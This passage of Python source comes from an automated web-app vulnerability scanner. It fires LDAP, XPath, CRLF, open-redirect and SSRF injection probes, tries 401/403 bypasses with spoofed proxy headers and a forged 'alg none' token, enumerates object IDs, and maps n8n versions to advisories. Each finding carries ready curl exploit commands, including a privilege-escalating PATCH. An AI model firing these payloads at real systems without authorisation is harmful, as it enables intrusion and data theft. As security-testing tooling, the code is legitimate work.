                    "remediation": "Resolve to a canonical path and confirm it stays within an allowed base dir; use basename()."}
    return None


# ── LDAP / XPath injection (error-based, low false-positive) ──────────────────
# Coverage gap surfaced by the xalgord "Massive Web-App Pentest Notes" methodology
# (Phase 10). Both are error-signature based and self-confirming, so they stay quiet
# on normal apps and only fire on real injection.
LDAP_PROBES = ["*", ")", "(", "*)(uid=*))(|(uid=*", ")(cn=*", "*()|&'"]
LDAP_ERROR_SIGNATURES = [
    "javax.naming.directory", "javax.naming.namingexception", "com.sun.jndi.ldap",
    "ldapexception", "invalid dn syntax", "bad search filter", "ldap_search",
    "ldap_bind", "supplied argument is not a valid ldap", "ldap: error code",
    "invalid attribute", "com.novell.ldap", "unbalanced parenthesis", "nsldaperror",
]
XPATH_PROBES = ["'", "\"", "']", "\"]", "'(", "')", "' or '1'='1"]
XPATH_ERROR_SIGNATURES = [
    "xpathexception", "xpatheval", "simplexmlelement::xpath", "xmlxpatheval",
    "invalid predicate", "invalid expression", "unterminated string",
    "a closing bracket expected", "system.xml.xpath", "ms.internal.xml",
    "org.apache.xpath", "unexpected end of expression", "xpath error",
    "warning: xpath", "xmlxpathcompopeval", "sablotron",
]


def _sig_in(text: str, sigs: list) -> Optional[str]:
    low = (text or "").lower()
    return next((s for s in sigs if s in low), None)


def deep_ldap_param(url: str, param: str) -> Optional[dict]:
    """LDAP injection — an unescaped filter metacharacter raises an LDAP/JNDI
    error that a benign value does not."""
    benign = _rand_marker("ld")
    try:
        _, _, bb = http_get(_set_param(url, param, benign), timeout=8)
    except Exception:
        return None
    if _sig_in(bb.decode("utf-8", "replace"), LDAP_ERROR_SIGNATURES):
        return None  # app errors on normal input too — not injection-triggered
    for p in LDAP_PROBES:
        try:
            _, _, b = http_get(_raw_append(url, param, benign + p), timeout=8)
        except Exception:
            continue
        if _sig_in(b.decode("utf-8", "replace"), LDAP_ERROR_SIGNATURES):
            return {"severity": "High", "category": "ldap-injection",
                    "title": f"LDAP injection in '{param}' (error-based)",
                    "url": _raw_append(url, param, "PAYLOAD" + p),
                    "detail": f"The LDAP filter metacharacter {p!r} raised an LDAP/JNDI error that a "
                              "benign value did not — input reaches the LDAP search filter unescaped. "
                              "Escalate with auth-bypass filters such as `*)(uid=*))(|(uid=*`.",
                    "command": f'curl -s "{_raw_append(url, param, "*" + p)}"',
                    "remediation": "Escape LDAP filter metacharacters per RFC 4515 ( ( ) * \\ NUL ) or use an allow-list."}
    return None


def deep_xpath_param(url: str, param: str) -> Optional[dict]:
    """XPath / XML injection — error-based, confirmed when balancing the quote
    clears the error (same self-confirm as the SQLi error path)."""
    for p in XPATH_PROBES:
        try:
            _, _, b = http_get(_set_param(url, param, _rand_marker("xp") + p), timeout=8)
        except Exception:
            continue
        if _sig_in(b.decode("utf-8", "replace"), XPATH_ERROR_SIGNATURES):
            try:
                _, _, b2 = http_get(_set_param(url, param, _rand_marker("xp") + p + p), timeout=8)
            except Exception:
                b2 = b""
            if not _sig_in(b2.decode("utf-8", "replace"), XPATH_ERROR_SIGNATURES):
                return {"severity": "High", "category": "xpath-injection",
                        "title": f"XPath / XML injection in '{param}' (error-based)",
                        "url": _set_param(url, param, "PAYLOAD" + p),
                        "detail": f"Injecting {p!r} raised an XPath error; a balanced {p + p!r} removed it "
                                  "(the error is injection-triggered, not static). XPath queries can be "
                                  "subverted for auth bypass / data extraction (e.g. `' or '1'='1`).",
                        "command": f'curl -s "{_set_param(url, param, "1" + p)}"',
                        "remediation": "Use parameterised / precompiled XPath; escape quotes in user-supplied values."}
    return None


def deep_open_redirect_param(url: str, param: str) -> Optional[dict]:
    """Open redirect — confirmed by an off-site Location header."""
    for payload in OPEN_REDIRECT_PAYLOADS:
        probe = _set_param(url, param, payload)
        try:
            st, h, b = http_get(probe, follow=False, timeout=6)
        except Exception:
            continue
        loc = norm_headers(h).get("location", "")
        if st in (301, 302, 303, 307, 308) and re.search(r"https?://(?:[^/]*\.)?evil\.example\.com", loc):
            return {"severity": "Medium", "category": "open-redirect",
                    "title": f"Open redirect in '{param}'",
                    "url": probe,
                    "detail": f"HTTP {st} → Location: {loc[:90]} (attacker-controlled host). "
                              "Chain to OAuth redirect_uri / token theft for ATO before reporting standalone.",
                    "command": f'curl -si -o /dev/null -w "%{{http_code}} %{{redirect_url}}\\n" "{probe}"',
                    "remediation": "Allowlist redirect targets; permit only relative paths or known hosts."}
    return None


CRLF_ENCODINGS = ["%0d%0a", "%0D%0A", "\r\n", "%250d%250a", "%E5%98%8A%E5%98%8D", "%0d%0a%20"]


def deep_crlf_param(url: str, param: str) -> Optional[dict]:
    """CRLF / HTTP header injection — confirmed only when our injected header
    actually appears in the RESPONSE headers (not merely reflected in the body)."""
    marker = _rand_marker("crlf")
    for enc in CRLF_ENCODINGS:
        payload = f"1{enc}X-Crlf-Inj: {marker}"
        probe = _raw_append(url, param, quote(payload, safe="%"))
        try:
            st, h, _ = http_get(probe, follow=False, timeout=8)
        except Exception:
            continue
        hh = norm_headers(h)
        # the injected header name/value showing up in the response headers = CRLF
        if hh.get("x-crlf-inj", "").strip() == marker or any(
                marker in f"{k}:{v}" for k, v in hh.items() if k.startswith("x-crlf")):
            return {"severity": "Medium", "category": "crlf",
                    "title": f"CRLF / HTTP header injection in '{param}'",
                    "url": probe,
                    "detail": f"Injected `{enc}X-Crlf-Inj: {marker}` via '{param}' and the header "
                              "appeared in the RESPONSE. Can chain to Set-Cookie fixation, cache "
                              "poisoning, or reflected XSS (add a body). Confirm the chain before reporting.",
                    "command": f'curl -sik "{probe}"   # look for the injected X-Crlf-Inj header',
                    "remediation": "Strip/encode CR (%0d) and LF (%0a) from any value placed into a response header or redirect Location."}
    return None


def deep_ssrf_param(url: str, param: str, oob: str, active: bool) -> Optional[dict]:
    """SSRF — OOB callback (active) else flag metadata-reachable param as a lead."""
    if active and oob:
        marker = _rand_marker("ssrf")
        cbhost = oob.split("://", 1)[-1].strip("/")
        # token in the sub-domain so BOTH DNS and HTTP interactions correlate
        cb = f"http://{marker}.{cbhost}/{marker}"
        try:
            http_get(_set_param(url, param, cb), timeout=10)
        except Exception:
            pass
        return {"severity": "High", "category": "ssrf",
                "title": f"SSRF probe dispatched on '{param}' — check OOB listener",
                "url": _set_param(url, param, cb),
                "oob_token": marker,
                "detail": f"Injected OOB callback into '{param}'. A hit on {oob} for token {marker} "
                          "CONFIRMS SSRF; no hit = not confirmed (not a finding on its own).",
                "command": f'curl -s "{_set_param(url, param, cb)}"   # watch interactsh/Collaborator for {marker}',
                "remediation": "Allowlist outbound hosts; block RFC1918 + 169.254.169.254; disable unused URL schemes."}
    return None


def active_param_targets(result: "ScanResult", scan_urls: list, base_url: str,
                         max_urls: int = 40) -> list:
    """Collect parameterised URLs from the whole discovered surface.

    Pulls from result.endpoints (wayback/JS), live hosts and scan URLs. When a
    host has mined param NAMES but no parameterised URL, synthesises test URLs so
    injection still has something to fire at."""
    from urllib.parse import urlsplit, urljoin
    targets, seen = [], set()
    # Resolve relative endpoints (e.g. "/api/features?x=1") against the TARGET
    # origin — never prepend "https://" onto a path, which used to turn
    # "/api/features" into host "api" (the bogus https://api/features SSRF probe).
    _sp = urlsplit(base_url)
    _origin = f"{_sp.scheme or 'https'}://{_sp.netloc}" if _sp.netloc else base_url.rstrip('/')

    def _abs(u: str) -> str:
        return u if u.startswith("http") else urljoin(_origin + "/", u.lstrip("/"))

    def _add(u):
        if not u or u in seen:
            return
        seen.add(u)
        targets.append(u)

    # the explicit base/scan URLs first (a user-supplied --url may carry its own query)
    if "?" in base_url and "=" in base_url.split("?", 1)[1]:
        _add(base_url)
    for u in (result.endpoints or []):
        if "?" in u and "=" in u.split("?", 1)[1]:
            _add(_abs(u))
    for u in scan_urls:
        if "?" in u and "=" in u.split("?", 1)[1]:
            _add(u)
    # synthesise from mined parameter names against the base URL + known endpoints
    mined = (result.parameters or [])[:12]
    if mined:
        roots = list(dict.fromkeys([base_url] + scan_urls[:3]
                                   + [u for u in (result.endpoints or []) if "?" not in u][:5]))
        for root in roots[:4]:
            root = _abs(root)
            qs = "&".join(f"{p}=1" for p in mined[:8])
            _add(f"{root}{'&' if '?' in root else '?'}{qs}")
    return targets[:max_urls]


def run_deep_injection(targets: list, oob: str = "", active: bool = False,
                       max_params: int = 8) -> list:
    """Drive every per-param deep check across the discovered parameterised URLs."""
    from urllib.parse import urlsplit, parse_qsl
    findings, tested = [], set()
    for url in targets:
        try:
            params = [k for k, _ in parse_qsl(urlsplit(url).query, keep_blank_values=True)]
        except Exception:
            params = []
        if not params:
            continue
        base_status, base_len = _body_len(url)
        for param in params[:max_params]:
            key = (urlsplit(url).netloc + urlsplit(url).path, param)
            if key in tested:
                continue
            tested.add(key)
            for fn in (
                lambda: deep_sqli_param(url, param, base_status, base_len, active),
                lambda: deep_lfi_param(url, param),
                lambda: deep_nosqli_param(url, param, base_status),
                lambda: deep_ldap_param(url, param),
                lambda: deep_xpath_param(url, param),
                lambda: deep_open_redirect_param(url, param),
                lambda: deep_crlf_param(url, param),
                lambda: deep_cmdi_param(url, param, oob, active),
                lambda: deep_ssrf_param(url, param, oob, active),
            ):
                try:
                    f = fn()
                except Exception:
                    f = None
                if f:
                    findings.append(f)
    return findings


# ══════════════════════════════════════════════════════════════════════════════
# v5.9.2: API endpoint auto-exploit — automate the "manual" access-control work
# SAFE BY DESIGN: GET + OPTIONS only. It NEVER auto-fires PUT/POST/DELETE at a
# live endpoint (that could delete/overwrite real data). Confirm-first: a finding
# is only CONFIRMED when a response actually returns sensitive data.
# ══════════════════════════════════════════════════════════════════════════════
_SENSITIVE_KEY_RE = re.compile(
    r'"(?:e-?mail|phone|tel|token|secret|api[_-]?key|password|passwd|credential|'
    r'ssn|iban|card|cvv|access[_-]?token|refresh[_-]?token|private[_-]?key|'
    r'first[_-]?name|last[_-]?name|full[_-]?name|date[_-]?of[_-]?birth|dob|'
    r'address|session|authToken|bearer)"\s*:', re.I)
_AUTHWALL_RE = re.compile(
    r'(sign[\s_-]?in|log[\s_-]?in|unauthor|forbidden|access denied|'
    r'please authenticate|not authenticated|csrf|<!doctype html|<html)', re.I)

def _header_list_to_dict(items) -> dict:
    """Turn ['Cookie: a=b', 'Authorization: Bearer x'] into a headers dict."""
    out = {}
    for s in (items or []):
        if ":" in s:
            k, v = s.split(":", 1)
            out[k.strip()] = v.strip()
    return out

def _api_endpoints_for(result, base_url: str, limit: int = 40) -> list:
    from urllib.parse import urlsplit, urljoin
    sp = urlsplit(base_url)
    origin = f"{sp.scheme or 'https'}://{sp.netloc}" if sp.netloc else base_url.rstrip("/")
    eps = []
    for e in (result.endpoints or []):
        if "/api/" in e or e.rstrip("/").endswith("/api"):
            full = e if e.startswith("http") else urljoin(origin + "/", e.lstrip("/"))
            if urlsplit(full).netloc == sp.netloc:
                eps.append(full.split("#")[0])
    return list(dict.fromkeys(eps))[:limit]

def _sensitive_keys_in(body: str) -> list:
    return sorted({m.strip('": ').lower() for m in _SENSITIVE_KEY_RE.findall(body or "")})[:8]

def auto_test_api_endpoints(result, base_url: str) -> list:
    """Unauthenticated auto-probe of every discovered /api/ endpoint:
      (1) MISSING AUTHORIZATION — GET returns sensitive data with no token → CONFIRMED.
      (2) Dangerous write methods ADVERTISED via OPTIONS Allow header → review lead
          (we do NOT execute the write — that would be destructive)."""
    findings = []
    eps = _api_endpoints_for(result, base_url)
    for url in eps:
        try:
            st, hh, bo = http_get(url, follow=False, timeout=10)
        except Exception:
            continue
        body = bo.decode("utf-8", "replace")[:40000] if bo else ""
        ctype = (hh.get("content-type") or "").lower()
        is_json = ("json" in ctype) or body.strip()[:1] in "[{"
        keys = _sensitive_keys_in(body)
        path = urlparse(url).path
        # (1) broken access control — private data served with no auth
        if st == 200 and is_json and keys and not _AUTHWALL_RE.search(body):
            findings.append({
                "severity": "High", "category": "missing-authz",
                "title": f"Unauthenticated API returns sensitive data: {path}",
                "url": url,
                "evidence": f"HTTP 200 {ctype or 'json'} with NO auth; sensitive keys: {', '.join(keys)}",
                "exploit": {"verdict": "yes",
                    "impact": "Broken access control — private/user data reachable with no authentication.",
                    "steps": [f"curl -s '{url}'   # no Authorization/Cookie → returns the keys above"]},
                "remediation": "Require authentication AND per-object authorization before returning data."})
        # (2) OPTIONS — advertise dangerous methods (SAFE: we never send the write)
        try:
            os_, oh, _ = http_get(url, method="OPTIONS", follow=False, timeout=8)
            allow = (oh.get("allow") or oh.get("access-control-allow-methods") or "").upper()
        except Exception:
            allow = ""
        dangerous = [m for m in ("PUT", "DELETE", "PATCH", "POST") if m in allow]
        if dangerous:
            findings.append({
                "severity": "Low", "category": "api-surface",
                "title": f"Write methods advertised on {path}: {', '.join(dangerous)}",
                "url": url,
                "evidence": f"OPTIONS Allow: {allow} — state-changing methods exposed (not executed by the scanner).",
                "exploit": {"verdict": "manual",
                    "impact": "Potential unauthenticated/broken-authz write — test by hand WITH YOUR OWN account.",
                    "steps": [f"# With your own session, carefully test one of: {', '.join(dangerous)} {url}",
                              "# Confirm authz + mass-assignment (see Payloads/mass_assignment.txt). Do NOT run blind writes."]},
                "remediation": "Restrict and authorize state-changing methods; disable unused verbs."})
    return findings

def auto_idor_diff(result, base_url: str, auth_a: dict, auth_b: dict) -> list:
    """Authenticated 2-account access-control auto-diff (GET-only, Autorize-style).
    Fetches each /api/ endpoint unauth, as A, and as B, then classifies:
      - unauth already returns A-grade data   → missing authentication (CONFIRMED)
      - A and B get IDENTICAL sensitive bodies on a user-scoped endpoint
                                               → possible cross-user exposure (REVIEW)
    GET-only on purpose: proving BOLA by writing would be destructive. Mass-
    assignment (needs writes) stays in the manual playbook."""
    import hashlib
    findings = []
    if not (auth_a and auth_b):
        return findings
    eps = _api_endpoints_for(result, base_url)
    def _get(url, hdr):
        try:
            st, hh, bo = http_get(url, headers=hdr or None, follow=False, timeout=10)
            return st, (hh.get("content-type") or "").lower(), bo.decode("utf-8", "replace")[:40000] if bo else ""
        except Exception:
            return 0, "", ""
    for url in eps:
        path = urlparse(url).path
        ua_st, ua_ct, ua_b = _get(url, None)
        a_st, a_ct, a_b = _get(url, auth_a)
        b_st, b_ct, b_b = _get(url, auth_b)
        a_keys = _sensitive_keys_in(a_b)
        a_json = ("json" in a_ct) or a_b.strip()[:1] in "[{"
        # missing authentication: unauth gets the same sensitive payload as A
        if (a_st == 200 and a_json and a_keys and ua_st == 200
                and _similar(ua_b, a_b) and not _AUTHWALL_RE.search(ua_b)):
            findings.append({
                "severity": "High", "category": "missing-authz",
                "title": f"Endpoint served without authentication: {path}",
                "url": url,
                "evidence": f"Unauthenticated body ≈ authenticated body ({len(ua_b)}B≈{len(a_b)}B); keys: {', '.join(a_keys)}",
                "exploit": {"verdict": "yes", "impact": "Broken authentication — data returned with no session.",
                    "steps": [f"curl -s '{url}'   # no creds → same data account A sees"]},
                "remediation": "Require a valid session; do not serve user data to anonymous requests."})
            continue
        # possible cross-user exposure: A and B get IDENTICAL sensitive, user-scoped data
        if (a_st == 200 and b_st == 200 and a_json and a_keys
                and _hash(a_b) == _hash(b_b) and not _similar(ua_b, a_b)
                and _PRIVATE_EP_RE.search(path)):
            findings.append({
                "severity": "High", "category": "idor",
                "title": f"Possible cross-user data exposure (BOLA): {path}",
                "url": url,
                "evidence": (f"User-scoped endpoint returns the SAME body to account A and account B "
                             f"({len(a_b)}B), but differs from anonymous — not isolated per user. Keys: {', '.join(a_keys)}"),
                "exploit": {"verdict": "manual",
                    "impact": "Two different users receive identical private data — confirm it's A's data shown to B.",
                    "steps": [f"# Compare as A vs B in Burp: {url}",
                              "# Confirm the body is user-A-specific data reaching user B (see writeups/access-control.md)."]},
                "remediation": "Scope every object to the authenticated principal; enforce per-object authorization."})
    return findings

def _hash(s: str) -> str:
    import hashlib
    return hashlib.sha1((s or "").encode("utf-8", "replace")).hexdigest()

def _similar(a: str, b: str, tol: float = 0.05) -> bool:
    """Rough body-equality: identical hash, or within `tol` length and same prefix."""
    a, b = a or "", b or ""
    if not a and not b:
        return False
    if _hash(a) == _hash(b):
        return True
    la, lb = len(a), len(b)
    if max(la, lb) == 0:
        return False
    return abs(la - lb) / max(la, lb) <= tol and a[:200] == b[:200]

_PRIVATE_EP_RE = re.compile(
    r'/(me|account|profile|user|users|setting|credential|memory|preference|'
    r'notification|storage|billing|payment|order|invoice|token|secret|session)s?\b', re.I)

# ── Expanded SAFE API auto-testing (GET/HEAD/OPTIONS only) ────────────────────
# Automates the "test these by hand" API playbook with read-only probes grounded
# in current API-hacking writeups (OWASP API Top-10, PortSwigger, HackTricks 403/401
# bypasses, Unit42 BOLA automation). HARD RULE: we never send a blind state-changing
# verb (PUT/POST/PATCH/DELETE) — mass-assignment/writes stay manual with a ready curl.
_UUID_RE = re.compile(r'[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}', re.I)
_PRIV_FIELD_RE = re.compile(
    r'"(?:is[_-]?admin|admin|role|roles|is[_-]?staff|is[_-]?superuser|permission|'
    r'permissions|scope|scopes|plan|tier|verified|email[_-]?verified|balance|credit|'
    r'quota|owner|group[_-]?id|org[_-]?id|tenant[_-]?id|account[_-]?type)"\s*:', re.I)
_FAKE_BEARER = "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.eyJzdWIiOiJib3VudHktcmVjb24ifQ."

def _body_of(bo):          # bytes → capped str
    return bo.decode("utf-8", "replace")[:40000] if bo else ""

def _authz_bypass_variants(url: str):
    """(label, url, extra_headers) read-only 401/403 bypass attempts — GET only."""
    from urllib.parse import urlsplit
    sp = urlsplit(url); path = sp.path or "/"; q = ("?" + sp.query) if sp.query else ""
    origin = f"{sp.scheme}://{sp.netloc}"
    out = []
    # path-normalisation / case / encoding tricks (each still a GET to a URL variant)
    pv = []
    if not path.endswith("/"): pv.append(path + "/")
    pv += [path + "/.", path + "/..;/", "/%2e" + path, path + "%20", path + "%09",
           path + "..;/", path + ";/", path + "/~", path.upper() if path != path.upper() else None,
           "//" + path.lstrip("/"), path + ".json"]
    for p in pv:
        if p: out.append(("path:" + p, origin + p + q, {}))
    # reverse-proxy / trust-header rewrites (sent to the ORIGINAL blocked url)
    for hk, hv in [("X-Original-URL", path), ("X-Rewrite-URL", path),
                   ("X-Forwarded-For", "127.0.0.1"), ("X-Forwarded-Host", "localhost"),
                   ("X-Originating-IP", "127.0.0.1"), ("X-Remote-IP", "127.0.0.1"),
                   ("X-Client-IP", "127.0.0.1"), ("X-Custom-IP-Authorization", "127.0.0.1"),
                   ("X-Original-Host", "localhost")]:
        out.append(("hdr:" + hk, url, {hk: hv}))
    return out[:22]

def api_deep_probe(result, base_url: str, auth_a: dict = None, allow_enum: bool = True) -> list:
    """SAFE, read-only auto-tests for every discovered /api/ endpoint:
      (A) broken auth  — a GARBAGE bearer token still returns private data
      (B) 401/403 authz bypass — a path/header variant unlocks a blocked endpoint
      (C) BOLA / object enumeration — neighbour IDs return other valid objects
      (D) mass-assignment LEAD — privileged fields in the object shape (write stays manual)
    All GET/HEAD only. (A)-(C) emit CONFIRMED/REVIEW; (D) is a manual lead with a curl."""
    findings = []
    eps = _api_endpoints_for(result, base_url)
    for url in eps:
        path = urlparse(url).path
        # baseline unauth GET
        try:
            b_st, b_h, b_bo = http_get(url, follow=False, timeout=10)
        except Exception:
            continue
        b_body = _body_of(b_bo)
        b_ct = (b_h.get("content-type") or "").lower()
        b_json = ("json" in b_ct) or b_body.strip()[:1] in "[{"
        keys = _sensitive_keys_in(b_body)

        # (A) broken auth — garbage token accepted (only meaningful if it 200s w/ data)
        if b_st in (401, 403):
            try:
                g_st, g_h, g_bo = http_get(url, headers={"Authorization": _FAKE_BEARER}, follow=False, timeout=10)
                g_body = _body_of(g_bo)
                if g_st == 200 and (("json" in (g_h.get("content-type") or "").lower()) or g_body.strip()[:1] in "[{") \
                        and _sensitive_keys_in(g_body) and not _AUTHWALL_RE.search(g_body):
                    findings.append({
                        "severity": "High", "category": "broken-auth",
                        "title": f"API accepts an invalid/forged token: {path}",
                        "url": url,
                        "evidence": f"Blocked ({b_st}) with no auth, but a FORGED '{_FAKE_BEARER[:28]}…' token → HTTP 200 JSON with {', '.join(_sensitive_keys_in(g_body))}.",
                        "exploit": {"verdict": "yes", "impact": "Authentication not verified — any bearer string is accepted.",
                            "steps": [f"curl -s '{url}' -H 'Authorization: {_FAKE_BEARER}'"]},
                        "remediation": "Verify token signature/expiry server-side; reject malformed/unsigned tokens."})
            except Exception:
                pass

            # (B) 401/403 authz bypass — read-only path/header variants
            for label, vurl, vhdr in _authz_bypass_variants(url):
                try:
                    v_st, v_h, v_bo = http_get(vurl, headers=vhdr or None, follow=False, timeout=8)
                except Exception:
                    continue
                v_body = _body_of(v_bo)
                v_json = ("json" in (v_h.get("content-type") or "").lower()) or v_body.strip()[:1] in "[{"
                if v_st == 200 and v_json and _sensitive_keys_in(v_body) and not _AUTHWALL_RE.search(v_body):
                    curl = (f"curl -s '{vurl}'" + ("".join(f" -H '{k}: {val}'" for k, val in (vhdr or {}).items())))
                    findings.append({
                        "severity": "High", "category": "authz-bypass",
                        "title": f"403/401 authorization bypass on {path} via {label.split(':')[0]}",
                        "url": vurl,
                        "evidence": f"Original returns {b_st}; variant `{label}` → HTTP 200 JSON with {', '.join(_sensitive_keys_in(v_body))}.",
                        "exploit": {"verdict": "yes", "impact": "Access-control check bypassed by request normalisation/trust-header; private data exposed.",
                            "steps": [curl]},
                        "remediation": "Normalise the path before authorizing; never trust X-Original-URL/X-Rewrite-URL/X-Forwarded-* from clients."})
                    break   # one confirmed bypass per endpoint is enough

        # (C) BOLA / object enumeration — only on endpoints that expose data
        if allow_enum and b_st == 200 and b_json and keys:
            m = re.search(r'/(\d{1,12})(?=/|$)', path)
            hdr = auth_a or None
            if m:
                base_id = int(m.group(1)); hit = []
                for nid in (base_id - 1, base_id + 1, base_id + 2):
                    if nid < 0: continue
                    nurl = url.replace(f"/{base_id}", f"/{nid}", 1)
                    try:
                        n_st, n_h, n_bo = http_get(nurl, headers=hdr, follow=False, timeout=8)
                    except Exception:
                        continue
                    n_body = _body_of(n_bo)
                    n_json = ("json" in (n_h.get("content-type") or "").lower()) or n_body.strip()[:1] in "[{"
                    if n_st == 200 and n_json and _sensitive_keys_in(n_body) and not _similar(n_body, b_body):
                        hit.append(nid)
                if hit:
                    findings.append({
                        "severity": "High", "category": "idor",
                        "title": f"BOLA/IDOR — neighbouring object IDs are reachable: {path}",
                        "url": url,
                        "evidence": f"Changing the id {base_id} → {hit} returns different valid objects with sensitive keys "
                                    f"({'authenticated as A' if hdr else 'with no/one credential'}). Predictable-ID enumeration.",
                        "exploit": {"verdict": "yes" if not hdr else "manual",
                            "impact": "Objects are addressable by guessable ID without per-object authorization → mass data access.",
                            "steps": [f"for i in $(seq {max(0,base_id-3)} {base_id+3}); do curl -s '{url.replace('/'+str(base_id),'/\'$i\'',1)}'"
                                      + (f" -H 'Authorization: …'" if hdr else "") + "; done"]},
                        "remediation": "Authorize every object against the caller; prefer unguessable IDs AND enforce ownership."})
            elif _UUID_RE.search(path):
                findings.append({
                    "severity": "Low", "category": "idor",
                    "title": f"UUID-addressed object — verify per-object authz: {path}",
                    "url": url,
                    "evidence": "Endpoint is keyed by a UUID; UUIDs raise enumeration cost but are NOT an access control. Confirm with a 2nd account.",
                    "exploit": {"verdict": "manual", "impact": "Possible BOLA if the UUID of another user's object is leaked elsewhere.",
                        "steps": [f"# Grab another account's object UUID (from its own responses), then: curl -s '{url}' as account A"]},
                    "remediation": "Enforce ownership on every object fetch regardless of identifier format."})

        # (D) mass-assignment LEAD — privileged fields in the shape (we DO NOT write)
        if b_st == 200 and b_json and _PRIV_FIELD_RE.search(b_body):
            priv = sorted({x.strip('": ').lower() for x in _PRIV_FIELD_RE.findall(b_body)})[:6]
            # only a lead when the endpoint also advertises a write verb
            try:
                _os, _oh, _ = http_get(url, method="OPTIONS", follow=False, timeout=6)
                allow = (_oh.get("allow") or _oh.get("access-control-allow-methods") or "").upper()
            except Exception:
                allow = ""
            if any(v in allow for v in ("PUT", "POST", "PATCH")):
                findings.append({
                    "severity": "Low", "category": "mass-assignment",
                    "title": f"Mass-assignment lead — privileged fields on a writable object: {path}",
                    "url": url,
                    "evidence": f"Object exposes privileged field(s) {priv} and advertises {allow}. Writes are NOT auto-sent (could corrupt data).",
                    "exploit": {"verdict": "manual",
                        "impact": "If the write accepts these fields, a user may escalate (e.g. set role/isAdmin/balance).",
                        "steps": [f"# WITH YOUR OWN account, try adding one privileged field to the body:",
                                  f"curl -s -X PATCH '{url}' -H 'Authorization: <you>' -H 'Content-Type: application/json' "
                                  f"-d '{{\"{priv[0] if priv else 'role'}\": \"admin\"}}'   # then re-read to confirm it stuck"]},
                    "remediation": "Server-side allow-list writable fields; never bind request bodies straight to the model."})
    return findings

# n8n REST endpoints that have historically been reachable pre-auth / leak config.
_N8N_UNAUTH_PATHS = ["/rest/settings", "/healthz", "/healthz/readiness", "/metrics",
                     "/rest/login", "/types/nodes.json", "/rest/active-workflows",
                     "/rest/settings/credentials", "/webhook-test/", "/form/"]
# Known n8n advisories (version-gated). Verify the live version before claiming any.
_N8N_CVES = [
    ("CVE-2026-21858", "< 1.121.0", "Critical", "Unauthenticated arbitrary file read via webhook/file handling (CVSS 10)."),
    ("CVE-2026-65014", "< 2.27.4 / < 2.28.0", "Medium", "DELETE /rest/test-webhook/:id registered before auth middleware — unauth cancel of a test webhook."),
    ("CVE-2026-54307", "< 2.26.2", "Medium", "Broken authorization in the public API (authenticated Editor on a shared workflow)."),
    ("CVE-2026-56348", "< 2.26.2", "Medium", "Credential exfiltration via /rest/dynamic-node-parameters/options (authenticated)."),
]
def _n8n_vt(v):
    """Lenient version→tuple: pulls the first numeric triplet out of any string
    (handles '< 1.121.0', '2.27.4', 'v1.2'). Separate from the strict _ver_tuple."""
    nums = re.findall(r'\d+', v or "")
    return tuple(int(x) for x in nums[:3]) if nums else ()

def n8n_probe(base_url: str, result=None) -> list:
    """n8n-specific SAFE probe: fingerprint, read-only hit known REST endpoints, and
    map the live version to published advisories. No state-changing requests."""
    from urllib.parse import urlsplit
    sp = urlsplit(base_url); origin = f"{sp.scheme or 'https'}://{sp.netloc}"
    findings = []
    # fingerprint + version from /rest/settings (public frontend settings on many installs)
    is_n8n = False; version = ""
    try:
        st, hh, bo = http_get(origin + "/rest/settings", follow=False, timeout=10)
        body = _body_of(bo)
        if st == 200 and ("n8n" in body.lower() or "versionCli" in body or "instanceId" in body):
            is_n8n = True
            mv = re.search(r'"versionCli"\s*:\s*"([^"]+)"', body) or re.search(r'"version"\s*:\s*"(\d+\.\d+\.\d+)"', body)
            version = mv.group(1) if mv else ""
            leaked = _sensitive_keys_in(body) or ([ "instanceId" ] if "instanceId" in body else [])
            findings.append({
                "severity": "Medium" if leaked else "Low", "category": "api-surface",
                "title": "n8n /rest/settings readable without authentication",
                "url": origin + "/rest/settings",
                "evidence": f"HTTP 200 exposes instance config{f' (version {version})' if version else ''}"
                            f"{'; keys: ' + ', '.join(leaked) if leaked else ''}.",
                "exploit": {"verdict": "yes", "impact": "Instance configuration/version disclosed pre-auth — aids targeting.",
                    "steps": [f"curl -s '{origin}/rest/settings'"]},
                "remediation": "Restrict /rest/settings to authenticated sessions; avoid leaking version/config."})
    except Exception:
        pass
    if not is_n8n:
        # cheap secondary fingerprint on the root
        try:
            st, hh, bo = http_get(origin + "/", timeout=8)
            if "n8n" in (_body_of(bo).lower() + (hh.get("x-powered-by","")).lower()):
                is_n8n = True
        except Exception:
            pass
    if not is_n8n:
        return findings
    # read-only sweep of historically-pre-auth endpoints
    for p in _N8N_UNAUTH_PATHS:
        try:
            st, hh, bo = http_get(origin + p, follow=False, timeout=8)
        except Exception:
            continue
        body = _body_of(bo); ct = (hh.get("content-type") or "").lower()
        if st == 200 and p not in ("/rest/settings",) and (("json" in ct and body.strip()[:1] in "[{") or p in ("/metrics", "/healthz")):
            sev = "Medium" if _sensitive_keys_in(body) else "Low"
            findings.append({
                "severity": sev, "category": "api-surface",
                "title": f"n8n endpoint reachable unauthenticated: {p}",
                "url": origin + p,
                "evidence": f"HTTP 200 {ct or ''}{'; sensitive keys: ' + ', '.join(_sensitive_keys_in(body)) if _sensitive_keys_in(body) else ''}.",
                "exploit": {"verdict": "yes" if _sensitive_keys_in(body) else "manual",
                    "impact": "Information/endpoint exposed without a session.",
                    "steps": [f"curl -s '{origin + p}'"]},
                "remediation": "Place every /rest/ route behind auth middleware; expose /metrics only internally."})
    # version → CVE mapping (review leads; verify before reporting)
    if version:
        vt = _n8n_vt(version)
        for cid, rng, sev, desc in _N8N_CVES:
            bound = _n8n_vt(rng.split("/")[0])
            if vt and bound and vt < bound:
                findings.append({
                    "severity": sev, "category": "cve",
                    "title": f"n8n {version} may be affected by {cid} ({rng})",
                    "url": origin,
                    "evidence": f"Live version {version} < {rng}. {desc}",
                    "exploit": {"verdict": "manual", "impact": desc,
                        "steps": [f"# Confirm against the official n8n advisory for {cid} before reporting (version-gated)."]},
                    "remediation": "Upgrade n8n to a fixed release."})
    return findings


# ── NEW: Wayback canary parameter extraction ──────────────────────────────────
def fetch_wayback_params(domain: str, limit: int = 200) -> list:
    """
    Fetch parameterised URLs from Wayback Machine CDX API.
    Returns deduplicated list of parameter names seen historically.
    """
    urls_with_params = []
    try:
        cdx_url = (
            f"http://web.archive.org/cdx/search/cdx"
            f"?url={domain}/*&output=text&fl=original&filter=statuscode:200"
            f"&filter=original:.*%3F.*&limit={limit}&collapse=urlkey"
        )
        st, _, b = http_get(cdx_url, timeout=20)
        if st == 200:
            for line in b.decode("utf-8","replace").splitlines():
                line = line.strip()
                if "?" in line:
                    urls_with_params.append(line)
